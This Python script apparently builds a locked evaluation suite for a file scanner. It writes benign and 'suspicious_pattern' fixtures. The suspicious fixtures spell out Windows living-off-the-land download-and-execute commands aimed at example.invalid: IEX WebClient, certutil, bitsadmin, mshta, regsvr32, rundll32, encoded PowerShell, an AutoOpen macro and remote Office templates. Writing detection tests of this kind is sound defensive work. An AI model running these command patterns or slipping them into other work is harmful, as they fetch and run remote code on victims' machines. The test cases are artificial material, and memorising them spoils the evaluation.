"""One-time deterministic suite authoring. Never executes fixture content."""
import base64
import hashlib
import json
from pathlib import Path
import sys

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
from ironshield.evaluation import fixture_bytes


def build_cases():
    development, reserved = [], []

    def add(destination, identity, name, content, label, family, expected=(), **extra):
        spec = content if isinstance(content, dict) else {"text": content}
        case = dict(id=identity, name=name, label=label, family=family,
                    split="development" if destination is development else "reserved",
                    provenance="Authored inert fixture; content is scanned as bytes and never executed. "
                               + ("Benign intent established from authored content." if label == "benign" else "A static pattern/coverage expectation, not verified malware."),
                    expected_reasons=list(expected), **spec, **extra)
        case["sha256"] = hashlib.sha256(fixture_bytes(case)).hexdigest()
        destination.append(case)

    benign = [
        ("ps-files", "list.ps1", "Get-ChildItem -File | Select-Object Name, Length", "ps-readonly"),
        ("ps-date", "date.ps1", "Get-Date -Format yyyy-MM-dd", "ps-date"),
        ("ps-function", "module.psm1", "function Get-Square { param([int]$Number) $Number * $Number }", "ps-functions"),
        ("batch-info", "info.bat", "@echo off\necho %COMPUTERNAME%", "batch-display"),
        ("cmd-list", "list.cmd", "dir /a-d /b .", "cmd-list"),
        ("vbs-math", "math.vbs", "WScript.Echo 21 * 2", "vbs-arithmetic"),
        ("js-sort", "sort.js", "const values = [3, 1, 2]; values.sort();", "javascript-data"),
        ("json-mod", "fabric.mod.json", '{"id":"example","name":"Example cosmetic mod","version":"1.0"}', "mod-metadata"),
        ("md-help", "help.md", "Download the game mod from https://example.invalid/mods. Review its author before installing.", "download-documentation"),
        ("xml-config", "settings.xml", '<settings><feature name="telemetry" enabled="false"/></settings>', "xml-settings"),
        ("csv-data", "counts.csv", "day,count\nMonday,12\nTuesday,18\n", "csv-data"),
        ("utility-help", "help.cmd", "certutil -?\nbitsadmin /?", "utility-help"),
        ("binary-words", "words.bin", {"hex": b"certutil\0bitsadmin\0https://example.invalid/docs".hex()}, "disconnected-markers"),
        ("literal-example", "training.txt", 'Training example only: "mshta.exe https://example.invalid/lesson". Do not run this.', "quoted-training-command"),
        ("ps-comment", "comment.ps1", "# Example to avoid: mshta.exe https://example.invalid/training\nWrite-Output 'Training only'", "commented-command"),
        ("plain-note", "notes.txt", "The weekly maintenance meeting is Thursday at noon.", "plain-note"),
    ]
    for identity,name,content,family in benign: add(development,identity,name,content,"benign",family)

    def rels(kind, target, mode="External"):
        return f'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}" TargetMode="{mode}" Target="{target}"/></Relationships>'

    containers = [
        ("zip-notes","notes.zip",[{"name":"readme.txt","text":"Release notes for an ordinary local project."}],"zip-notes"),
        ("zip-script","admin.zip",[{"name":"check.ps1","text":"Get-Volume | Select-Object DriveLetter, Size"}],"zip-readonly-script"),
        ("jar-metadata","example.jar",[{"name":"META-INF/MANIFEST.MF","text":"Manifest-Version: 1.0\n"},{"name":"fabric.mod.json","text":'{"id":"fixturemod","version":"1.0"}'}],"jar-packaging-only"),
        ("office-link","guide.docx",[{"name":"word/_rels/document.xml.rels","text":rels("hyperlink","https://example.invalid/guide")}],"office-hyperlink"),
        ("office-internal","internal.docx",[{"name":"word/_rels/settings.xml.rels","text":rels("attachedTemplate","template.dotx","Internal")}],"office-internal-template"),
        ("nested-notes","nested.zip",[{"name":"inner.zip","entries":[{"name":"readme.txt","text":"Ordinary nested notes"}]}],"nested-benign"),
    ]
    for identity,name,entries,family in containers: add(development,identity,name,{"entries":entries},"benign",family)
    patterns = [
        ("ps-webclient","loader.ps1",'IEX (New-Object Net.WebClient).DownloadString("https://example.invalid/inert")',"ps-webclient-download", "embedded_script"),
        ("certutil-fetch","fetch.cmd","certutil.exe -urlcache -split -f https://example.invalid/inert.bin inert.bin","certutil-fetch","living_off_land_chain"),
        ("bits-transfer","transfer.bat","bitsadmin /transfer fixture https://example.invalid/inert.bin inert.bin","bits-transfer","living_off_land_chain"),
        ("mshta-url","launch.txt","mshta.exe https://example.invalid/inert","mshta-remote","living_off_land_chain"),
        ("regsvr-remote","register.txt","regsvr32 /s /n /u /i:https://example.invalid/inert scrobj.dll","regsvr-remote","living_off_land_chain"),
        ("shortcut-marker","invoice.pdf.lnk","powershell.exe -command start-process https://example.invalid/inert","shortcut-marker-only","shortcut_command_chain"),
        ("office-template","template.docx",{"entries":[{"name":"word/_rels/settings.xml.rels","text":rels("attachedTemplate","https://example.invalid/inert.dotm")}]},"remote-template","office_external_relationship"),
        ("office-macro","macro.docm",{"entries":[{"name":"word/vbaProject.bin","text":"Sub AutoOpen()\nShell powershell.exe\nEnd Sub"}]},"vba-marker-only","office_macro_container"),
        ("zip-traversal","traversal.zip",{"entries":[{"name":"../outside.txt","text":"Harmless traversal entry fixture; never extracted."}]},"zip-traversal","archive_path_traversal"),
        ("ps-two-step","two-step.ps1","Invoke-WebRequest https://example.invalid/inert.ps1 -OutFile inert.ps1\n& ./inert.ps1","ps-download-then-invoke","embedded_script"),
        ("cmd-variable","indirect.cmd",'set "helper=mshta.exe"\n%helper% https://example.invalid/inert',"cmd-variable-launch","living_off_land_chain"),
        ("archive-launch","launch.zip",{"entries":[{"name":"runner.cmd","text":"mshta.exe https://example.invalid/archive-fixture"}]},"archive-remote-launch","living_off_land_chain"),
    ]
    for identity,name,content,family,reason in patterns: add(development,identity,name,content,"suspicious_pattern",family,[reason])
    gaps = [
        ("unsupported-rar","inert.rar","Not a real RAR payload","unsupported-rar",{}),
        ("prefix-limit","prefix.txt","Longer ordinary content "*8,"bounded-prefix",{"analysis_bytes":16}),
        ("entry-limit","limited.zip",{"entries":[{"name":"ordinary.txt","text":"x"*64}]},"zip-entry-budget",{"archive_limits":{"max_entry_scan_size":8}}),
        ("roblox-unknown","model.rbxm","Unknown inert model representation","roblox-unknown",{}),
        ("rels-malformed","broken.docx",{"entries":[{"name":"word/_rels/document.xml.rels","text":"<Relationships><broken"}]},"malformed-office",{}),
        ("nested-unsupported","nested.zip",{"entries":[{"name":"inside.7z","text":"Unsupported inert container"}]},"nested-unsupported",{}),
    ]
    for identity,name,content,family,extra in gaps: add(development,identity,name,content,"inspection_gap",family,expected_inspection="partial",**extra)

    # Reserved membership is authored before the baseline runs. No scanner rule is
    # tuned in this setup pass. This is a reserved regression set, not a blind benchmark.
    reserved_benign = [
        ("reserve-ps-cim","inventory.ps1","Get-CimInstance Win32_OperatingSystem | Select-Object Caption","cim-inventory"),
        ("reserve-batch-label","menu.bat","@echo off\ngoto done\n:done\necho Finished","batch-control-flow"),
        ("reserve-js-function","sum.js","function sum(a,b) { return a+b; }","javascript-functions"),
        ("reserve-vbs-string","greet.vbs",'WScript.Echo UCase("hello")',"vbs-strings"),
        ("reserve-json-network","network.json",'{"documentation":"https://example.invalid/api","execute":false}',"json-network-documentation"),
        ("reserve-mail","mail.docx",{"entries":[{"name":"word/_rels/document.xml.rels","text":rels("hyperlink","mailto:team@example.invalid")}]},"office-mailto"),
        ("reserve-archive-csv","table.zip",{"entries":[{"name":"table.csv","text":"item,amount\napple,4"}]},"archive-table"),
        ("reserve-help-text","training.md","The certutil and PowerShell utilities are used by administrators. Read the help before use.","utility-prose"),
    ]
    for identity,name,content,family in reserved_benign: add(reserved,identity,name,content,"benign",family)
    encoded = base64.b64encode("Write-Output 'Reserved inert encoded command'".encode("utf-16le")).decode()
    reserved_patterns = [
        ("reserve-msi","package.txt","msiexec /i https://example.invalid/inert.msi","msi-remote","living_off_land_chain"),
        ("reserve-rundll","loader.txt","rundll32.exe https://example.invalid/inert.dll,Entry","rundll-remote","living_off_land_chain"),
        ("reserve-wmic","process.cmd",'wmic process call create "not-a-real-program.exe"',"wmic-create","living_off_land_chain"),
        ("reserve-encoded","encoded.ps1","powershell.exe -EncodedCommand " + encoded,"encoded-powershell","powershell_encoded_payload"),
        ("reserve-shortcut-unc","remote.lnk",{"text":"\\\\example.invalid\\share\\inert.exe","encoding":"utf-16le"},"shortcut-unc-only","shortcut_remote_target"),
        ("reserve-external-object","object.docx",{"entries":[{"name":"word/_rels/document.xml.rels","text":rels("oleObject","https://example.invalid/inert.bin")}]},"external-object","office_external_relationship"),
        ("reserve-ps-alias","alias.ps1","iwr https://example.invalid/inert.ps1 -OutFile inert.ps1\n. ./inert.ps1","ps-alias-two-step","embedded_script"),
        ("reserve-quoted-utility","quoted.cmd",'"mshta.exe" "https://example.invalid/reserved"',"quoted-utility","living_off_land_chain"),
    ]
    for identity,name,content,family,reason in reserved_patterns: add(reserved,identity,name,content,"suspicious_pattern",family,[reason])
    reserve_gaps = [
        ("reserve-input-cap","large.zip",{"entries":[{"name":"plain.txt","text":"This is ordinary bounded container input."}]},"archive-input-budget",{"archive_limits":{"max_input_size":16}}),
        ("reserve-count-cap","count.zip",{"entries":[{"name":"a.txt","text":"one"},{"name":"b.txt","text":"two"}]},"archive-count-budget",{"archive_limits":{"max_file_count":1}}),
        ("reserve-depth-cap","depth.zip",{"entries":[{"name":"deep.zip","entries":[{"name":"note.txt","text":"A depth-limit fixture"}]}]},"archive-depth-budget",{"archive_limits":{"max_recursion_depth":1}}),
        ("reserve-xml-dtd","dtd.docx",{"entries":[{"name":"word/_rels/document.xml.rels","text":'<!DOCTYPE Relationships SYSTEM "file:///not-read"><Relationships/>'}]},"xml-dtd-rejection",{}),
    ]
    for identity,name,content,family,extra in reserve_gaps: add(reserved,identity,name,content,"inspection_gap",family,expected_inspection="partial",**extra)
    return development, reserved


def main():
    destination = ROOT / "validation/evaluation-v1"
    if destination.exists():
        raise RuntimeError("Evaluation v1 already exists. Author a new version instead of replacing locked cases.")
    development, reserved = build_cases()
    assert not ({c["sha256"] for c in development} & {c["sha256"] for c in reserved})
    assert not ({c["family"] for c in development} & {c["family"] for c in reserved})
    suites = {"development":dict(profile="controlled",cases=development), "reserved":dict(profile="controlled",cases=reserved)}
    reference = json.loads((ROOT / "validation/scanner-accuracy/local-reference.json").read_text())
    for case in reference["cases"]:
        case["family"] = "microsoft-signed-reference"
    reference["profile"] = "controlled"
    suites["local-reference"] = reference
    observations=[]
    for index,path in enumerate(sorted((ROOT / "validation/roblox-context/packaged").glob("file-*.json")),1):
        finding=json.loads(path.read_text())["summary"]["findings"][0]
        observations.append(dict(id=f"local-{index:02}",path=finding["path"],sha256=finding["sha256"],label="observation",
            split="local-observations",family="ordinary-use-" + Path(finding["path"]).suffix.lstrip("."),
            provenance="Previously authorized ordinary-use file; identity pinned by hash. Authorship and security labels are not independently verified."))
    assert len(observations)==25
    suites["local-observations"] = dict(profile="default",cases=observations)
    destination.mkdir(parents=True)
    lock={"schema":"ironshield.evaluation-suite-lock.v1", "frozen_scanner":"baselines/scanner-2026-09-16-v1",
          "policy":"Develop against development only. Reserved suite is for planned release checks; it is not an independent or blind malware benchmark.", "manifests":{}}
    for name,payload in suites.items():
        payload["schema"]="ironshield.evaluation-manifest.v1"
        target=destination/(name+".json")
        target.write_text(json.dumps(payload,indent=2),encoding="utf-8")
        lock["manifests"][name] = dict(file=target.name,sha256=hashlib.sha256(target.read_bytes()).hexdigest(),cases=len(payload["cases"]))
    (destination/"suite-lock.json").write_text(json.dumps(lock,indent=2),encoding="utf-8")
    print(json.dumps(lock,indent=2))


if __name__ == "__main__": main()
